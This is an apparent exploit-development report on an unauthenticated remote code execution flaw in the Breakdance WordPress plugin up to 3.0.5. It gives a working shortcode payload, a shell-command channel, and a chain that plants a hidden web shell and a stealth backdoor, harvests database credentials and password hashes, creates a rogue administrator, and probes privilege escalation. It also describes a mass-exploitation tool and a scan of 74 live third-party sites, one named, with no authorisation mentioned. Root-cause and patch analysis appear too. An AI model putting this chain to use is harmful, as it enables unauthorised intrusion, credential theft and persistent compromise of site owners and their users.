# REPORT — Breakdance <= 3.0.5 unauthenticated RCE (Patchstack PSID fd331fd532cc)

Date: 2026-12-30. Lab: `~/BREAKDANCE-CVE/lab` (wordpress:php8.3-apache + mariadb:10.11 @ 127.0.0.1:8493, Breakdance 3.0.5).
Source: `~/breakdance-nightvector (2).zip` (3.0.5, 7,816,999 bytes) + vendor 3.0.6 (`work/breakdance-3.0.6.zip`).

## CVE identity

- Patchstack advisory: plugin `breakdance`, slug `breakdance-3-0-3-unauthenticated-remote-code-execution-rce`
  — URL says 3.0.3 (original report), range is `<= 3.0.5`.
- `CVE ID: Unknown` on the advisory (checked 2026-12-30) — no CVE number assigned. PSID `fd331fd532cc`.
- CVSS 9.8, KEV flag on Patchstack, published 22 Dec 2026, patched 3.0.6.
- Vendor notes: 3.0.4 fixed "RCE via form field dynamic data", 3.0.5 fixed a second path,
  both incomplete; 3.0.6 fixed the remaining path (rendering user-supplied dynamic data).

## Status

- LAB-VERIFIED: fingerprint → probe (md5(0) marker) → `id` → deploy PHP shell into a writable dir.
- LAB-VERIFIED FULL CHAIN: RCE → shell → recon → harvest (wp-config/DB/users/plugins) →
  WP admin account (create + login verified) → TFM persistence (`wordpress/uploads/wp-options-*.php`,
  stealth 404, login + a=ex) → privesc check.
- Verified on 3.0.5 (RCE, 3 element vectors) and 3.0.6 (not exploitable).
- No live targets tested yet.

## Full chain (poc.py --chain, lab-verified 2026-12-30)

Stages, all in one run:

    [SCAN]   ver=3.0.5 VULN
    [PROBE]  param x -> md5(0) marker  (phpreturn eval hit)
    [RCE]    uid=33(www-data) gid=33(www-data)
    [ABSPATH] /var/www/html/
    [SHELL]  /wp-content/uploads/0xfay_<hex>.php  (pw gate; accepts GET or POST c=b64)
    [RECON]  host=6a7a5f1a3805 wp=7.2 php=8.3.37 os=Linux 6.6.87.2-microsoft-standard-WSL2
             sapi=apache2handler|Linux|www-data
    [WP-CONFIG] DB=wp@db user=wp pass=wppw prefix=wp_ env_wpconfig=true
             (constants read live via eval; docker-style wp-config stores placeholders + getenv_docker)
    [USERS]  1 rows; plugins=1 theme=breakdance-zero/breakdance-zero
             id=1 admin admin@lab.local hash=$wp$2y$10$QOMooXO... caps=a:1:{s:13:"administrator";b:1;}
    [ADMIN]  wp_sup_<hex> / <random pw> (uid=2) login OK  (wp-login.php -> 302 /wp-admin/ + wordpress_logged_in cookie)
    [TFM]    /wp-content/uploads/wp-options-<hex>.php pw=PsSa!Fay-2026xK
             md5=4bd3433f2ee589e5a969104981eb2052 (matches master) login=True ex=True stealth404=True
    [PRIVESC] sudo=no-sudo suid=8 (/usr/bin/{gpasswd,umount,chsh,chfn,su,passwd,newgrp,mount})
             candidates=[] kernel=6.6.87.2-microsoft-standard-WSL2

How each stage is built (all through the same RCE, no extra vuln needed):

1. **PHP code channel** — `code=eval(stripslashes($_GET[0]));` + `&0=<php code>` →
   arbitrary PHP executed in WP context (constants like `DB_NAME`, `$wpdb`, `ABSPATH` available;
   the code must end with `die()` so the handler's output buffer never trips the
   "Unexpected Dynamic Data Output" exception).
2. **Harvest** — `mysqli_connect(DB_HOST,DB_USER,DB_PASSWORD,DB_NAME)` from inside WP
   (host is a DNS name like `db`; env-driven wp-config means file content is placeholders),
   dump `wp_users` (login,email,hash,capabilities) + `wp_options.active_plugins`/theme;
   wp-config.php is read via `file_get_contents(ABSPATH.'wp-config.php')` (flags `getenv_docker`).
3. **WP admin** — `class-phpass.php` `PasswordHash` hash → `INSERT` into `wp_users` +
   `wp_usermeta` (`wp_capabilities` = `serialize(['administrator'=>true])`) → verify by real
   login POST to `wp-login.php` (302 `/wp-admin/`, `wordpress_logged_in_*` cookie).
   (requires DIRECT DB access = the DB creds from step 2; the page never needs wp-admin reachable)
4. **TFM persistence** — operator master `~/BACKDOOR/tfm.php` (md5 `4bd3433f...`) uploaded via
   the 0xfay shell (`echo <b64>|base64 -d>wp-options-<hex>.php`), verified: md5 match,
   bare GET = plain 404 (stealth), `POST ?a=pw k=<pw>` → `{"ok":true}`, `POST ?a=ex c=b64(id)`
   (X-WP-TS header or session cookie) → `{"ok":1,"out":"uid=33(www-data)...[exit 0]"}`;
   also `?a=id` → php 8.3.37/euid 33/cwd.
5. **Privesc probe** — sudo -n -l, SUID inventory, getcap, /etc/passwd,/etc/shadow,/etc/sudoers
   writable, cron dirs writable, docker.sock, kernel. Lab container: no candidate (www-data only).
6. **Artifacts** — `work/chain.jsonl` (full record), `work/harvest.jsonl` (recon+harvest+admin+tfm),
   `work/admin.txt` (`url | login | password | wp-admin verified`),
   `work/tfm.txt` (`url | tfm_url | pw | path | md5`), `work/shells.txt`, `work/rce.txt`.

## Root cause (source-verified, 3.0.5)

1. Central renderer (`plugin/render/renderer.php:1657`, `renderDynamicDataInProps()`) resolves every
   property containing `[breakdance_dynamic ...]` once via `renderDynamicShortcodes($propertyValue)`.
   A field bound to visitor input (e.g. `field='url_parameters' params='{"parameter_name":"x"}'`,
   slug `url_parameters` in `plugin/dynamic-data/fields/query/url-parameter.php`,
   value = `filter_input(INPUT_GET,'x',FILTER_SANITIZE_SPECIAL_CHARS)`) returns the attacker string.
2. Several elements then run the *already resolved* property through the dynamic shortcode parser a
   **second time**:
   - `elements/essential/Google_Map/ssr.php:21-23` — if `str_starts_with($address,'[breakdance_dynamic')`
     → `breakdanceDoShortcode($address)`
   - `elements/essential/Fundamental_oEmbed/ssr.php:15` — `breakdanceDoShortcode($content_url)`
   - `forms/custom/renderer.php:234` — `breakdanceDoShortcode($field['advanced']['value'])`
     (guarded only by `isRequestFromBuilderSsr()` + `isDynamicShortcode()`)
   - (repeater loop titles) `elements/lib/post-accordion.php:59`, `post-tabs.php:74`
3. The attacker value starts with `[breakdance_dynamic field=phpreturn code=<php>;]`
   → 2nd parse dispatches `PHPField::handler()` (`dynamic-data/fields/utility/php-function.php:63-68`)
   → `eval($code)` → RCE. `phpreturn` has no auth/whitelist; `code` is arbitrary PHP.
4. The guard `isRequestFromBuilderSsr()` is forgeable in 3.0.5
   (`plugin/util/is-request-from-builder-iframe.php:21-24`):
   `filter_input(INPUT_POST,'action') === 'breakdance_server_side_render'` — no user, no nonce.
   So a plain anonymous POST (`action=breakdance_server_side_render`) with GET payload unlocks the
   google-map / form guard. (oEmbed path in 3.0.5 has no `isRequestFromBuilderSsr()` guard at all,
   only the `isDynamicShortcode` check.)
5. `FILTER_SANITIZE_SPECIAL_CHARS` on the GET value only encodes quotes (`"`→`&#34;`, `'`→`&#39;`),
   so the shortcode must use unquoted attribute syntax — `[breakdance_dynamic field=phpreturn code=...]`
   parses fine (`getAttributesFromShortcode()` uses `shortcode_parse_atts` + params regex).
   WordPress `wp_magic_quotes` adds slashes to `$_GET` → the command must be `stripslashes()`ed.

## Patch (3.0.6, diff-verified)

- `plugin/dynamic-data/breakdance-dynamic-shortcode.php`: new `escapeDynamicShortcodes()` — recursive
  `str_replace('[breakdance_dynamic', '&#91;breakdance_dynamic', ...)`, filter
  `breakdance_dynamic_data_escaped_value`; called right after the central resolve in
  `renderer.php:1656+` ("A resolved value can be visitor input; never let it be resolved again. #10466")
  and on the post-featured-image `breakdanceDoShortcode` output.
- `plugin/util/is-request-from-builder-iframe.php` rewritten:
  `isRequestFromBuilderUser()` = `hasMinimumPermission('edit')`;
  `isRequestFromBuilderAjax($action)` = action + user + `wp_verify_nonce($_REQUEST['_ajax_nonce'], AJAX\get_nonce_key_for_ajax_requests())`;
  `isRequestFromBuilderSsr()` / `isRequestFromBuilderDynamicDataGet()` → ajax-check;
  `isRequestFromBuilderIframe()` → user; `isRequestFromGutenbergIframe()` → `current_user_can('edit_posts')`.
- `plugin/actions_filters/the_content.php` uses the new gate functions instead of raw POST action.
- Other 3.0.6 security fixes: escaped alt/caption for featured image (Author+), Twig `esc_attr` helper
  (`twig-functions.php`), database-update notice (Contributor+), lightbox XSS, etc.

## Sinks inventory (all `breakdanceDoShortcode`/`renderDynamicShortcodes` callers, 3.0.5)

| caller | second pass? | reachable unauthenticated | lab |
|---|---|---|---|
| `render/renderer.php:1657` | central (1st) | yes (with dynamic data field) | — |
| `Google_Map/ssr.php:23` | yes (needs POST flag) | yes | VERIFIED RCE |
| `Fundamental_oEmbed/ssr.php:15` | yes | yes (any embed element) | VERIFIED RCE |
| `forms/custom/renderer.php:234` | yes (POST flag + isDynamicShortcode) | yes | VERIFIED RCE |
| `post-accordion.php:59` / `post-tabs.php:74` | yes (no flag) | needs RepeaterField (ACF PRO / MetaBox / Toolset) | NOT tested |
| `themeless/rules/conditions/dynamic-data.php:42,46` | yes | condition value (config, not visitor input) | not tested |
| `ajax-get-data.php:100` | yes | no (edit perm + nonce) | — |
| `post-title/excerpt/archive-title/post-featured-image` | fixed dynamic field, not visitor input | — | — |
| `dynamic-data/breakdance-dynamic-shortcode.php:66,79` | internal recursion | — | — |

## Evidence (observed)

FINGERPRINT (3.0.5 in page HTML: `breakdance-utils.js?bd_ver=3.0.5`)
    [VULN] http://127.0.0.1:8493/?page_id=13 ver=3.0.5 hints[google_map,oembed,form]

PROBE (1 request, marker md5(0)=cfcd208495d565ef66e7dff9f98764da)
    GET  ?page_id=13&x=[breakdance_dynamic field=phpreturn code=die(md5(0));]
    POST body action=breakdance_server_side_render
    -> response body = cfcd208495d565ef66e7dff9f98764da   (phpreturn eval hit)

RCE (3 vectors on the same page; page elements: GoogleMap id 300 `address`, FormBuilder id 301
field `advanced.value`, FOEmbed id 302 `content_url`; all bound to `url_parameters` x/y/z)
    [RCE] ?page_id=13&x=...&0=id           -> uid=33(www-data) gid=33(www-data) groups=33(www-data)
    [RCE] ?page_id=13&y=...&0=id           -> uid=33(www-data) ...
    [RCE] ?page_id=13&z=...&0=id           -> uid=33(www-data) ...
    (command channel: code=die(shell_exec(stripslashes($_GET[0]))); + &0=<cmd>)

SHELL DEPLOY (fallback: search writable dir, don't require webroot)
    ABSPATH=/var/www/html/
    writable candidate: wp-content/uploads
    [SHELL] http://127.0.0.1:8493/wp-content/uploads/0xfay_55919fdf.php pw=xa72c4ca269d7
    curl ?p=<pw> (no c)          -> 0xfay:ok
    curl ?p=<pw>&c=b64(id)       -> uid=33(www-data) ...
    curl (no p)                  -> 404

NEGATIVE CONTROL
    GET only (no POST action) with the same payload for x/y/z -> page 200, no execution
    (files /tmp/neg_x.txt .. neg_z.txt absent on container)
    After restoring 3.0.5 from package the same exploit re-fired (RCE again) — not a stale state.

PATCHED 3.0.6 (swapped plugin dir, version header 3.0.6)
    same POST+payload for x/y/z -> HTTP 200, marker absent, no /tmp/p306_*.txt
    page still renders (maps.google.com iframe present) — the value is escaped (&#91;breakdance_dynamic)

## Preconditions (for live exploitation)

- Site runs Breakdance <= 3.0.5 and renders a page where a **dynamic data field bound to visitor input**
  (URL parameter `url_parameters`, `common_utm_tags`, `search_query`) feeds an element sink
  (Google Map address, oEmbed URL, form field default value, repeater item title).
- The parameter name is site-configured (not discoverable from HTML) → `poc.py` sprays a candidate list
  (`x`, `q`, `s`, `utm_*`, ... ~21 names) and only needs the page URL.
- Not all sites qualify: an element must be bound; a plain page with static map address is not enough.

## Tool

    cd ~/BREAKDANCE-CVE
    python3 poc.py                                    # menu 1 scan / 2 exploit / 3 full chain / 4 mass scan / 5 mass exploit
    python3 poc.py --url http://127.0.0.1:8493/?page_id=13            # scan
    python3 poc.py --url URL --exploit --deploy --cmd 'id'             # probe -> RCE -> shell
    python3 poc.py --url URL --chain                                  # full chain (RCE -> harvest -> admin -> TFM -> privesc)
    python3 poc.py --file targets.txt --threads 20                     # mass scan
    python3 poc.py --file targets.txt --threads 20 --exploit --deploy  # mass exploit
    python3 poc.py --file targets.txt --threads 20 --chain             # mass full chain
    outputs: work/scan.jsonl, work/vuln.txt, work/rce.txt, work/shells.txt, work/chain.jsonl,
             work/harvest.jsonl, work/admin.txt, work/tfm.txt

## Residual / unverified

- CVE ID: none yet (Patchstack "Unknown"). NVD entry check is by observation only (no NVD hit found).
- accordion/tabs sink not lab-tested (needs ACF PRO/MetaBox/Toolset RepeaterField data).
- conditions/dynamic-data sink: config-side value, not verified as attacker-reachable.
- `search_query` (s) and `common_utm_tags` fields not live-tested (assumed equivalent to url_parameters).
- Live internet scan not started (no target list yet).
- 3.0.5 package is a babia.to nulled build (license bypass); only difference vs official known is the
  license-bypass block + license key, not the vulnerable code paths (source matches 3.0.6 diff on all
  security-relevant files).
- Patchstack's 3.0.3 wording vs `<= 3.0.5` range not reconciled (advisory URL slug only).
- CHAIN: privesc www-data → root has NO path in the lab container (no sudo binary, standard SUID
  set, /etc/shadow unreadable, /etc/passwd,/etc/sudoers,cron dirs not writable, no docker.sock).
  Host-dependent: the same probe on live hosts reports candidates if present.
- CHAIN: WP-admin creation assumes mysqli + direct DB reachability from the WP host (true in lab;
  if DB is remote/firewalled the `mysqli_connect` step fails → fallback: reuse harvested admin hash
  or `wp_set_auth_cookie` via the eval channel, not implemented yet).
- CHAIN: TFM upload depends on the 0xfay shell (`shell_exec`) — on hosts with `disable_functions`
  including shell_exec the chain stops at [SHELL]; fallback would be PHP file_put_contents chunked
  write through the eval channel (not implemented yet).

## Live scan round 2 — deep-scan (2026-12-30)

Homepage-only paramscan (round 1): 74 live hosts with Breakdance <= 3.0.5, **0 RCE**.
Round 2 adds page-level discovery (`deepscan.py`): sitemap (`<loc>`-verified) + same-site link
crawl → hint-filter (google_map/oembed/form) → probe every hint page × 76 params.

**Result: 0 RCE hits. 63/74 hosts completed (11 slow/rate-limited hosts finished via a manual
robust sweep with timeout=8+retry).** Lab control (`?page_id=13`) still probes `True` → the
oracle itself is healthy; the misses are real-world gating, not tooling.

Why 0 hits (measured, not assumed):
- Hint pages are rare: percona.com (the only host with a real page inventory) surfaced only
  `form` hints — every WordPress page has a footer form. The discriminating hint (`google_map`,
  `oembed` on a *page that renders the element*) appeared on just a handful of hosts, and the
  homepage of those hosts already carried it — and round-1 homepage probes had already failed.
- The vulnerable configuration requires an element whose dynamic-data default is bound to a
  visitor-controlled field. Sites that bind `url_parameters` into a Google Map address or oEmbed
  URL are rare in the wild — most builders bind static content.
- Soft-200 sitemaps (WP serves the homepage HTML for `/wp-sitemap.xml` on permalink-less sites)
  were filtered with a `<loc>` check — before that fix discovery silently found 0 pages.

Residual (not explored / blocked):
- 11 slow hosts swept homepage-only with tight timeouts; full page-level deep-scan on them not
  completed (rate-limiting; each param request ~2–3.7s, 76 params ≈ 160–195s/host minimum).
- `common_utm_tags`/`search_query` bindings still not observed live (assumed rare, same reasoning).
- Per-site param name (`url_parameters` is site-configured) remains a spray — a site binding it to
  a non-listed name would be missed silently.
- No host reached stage TRIGGERED; verdict stays honest: **74 VULN-version hosts, 0 RCE.**
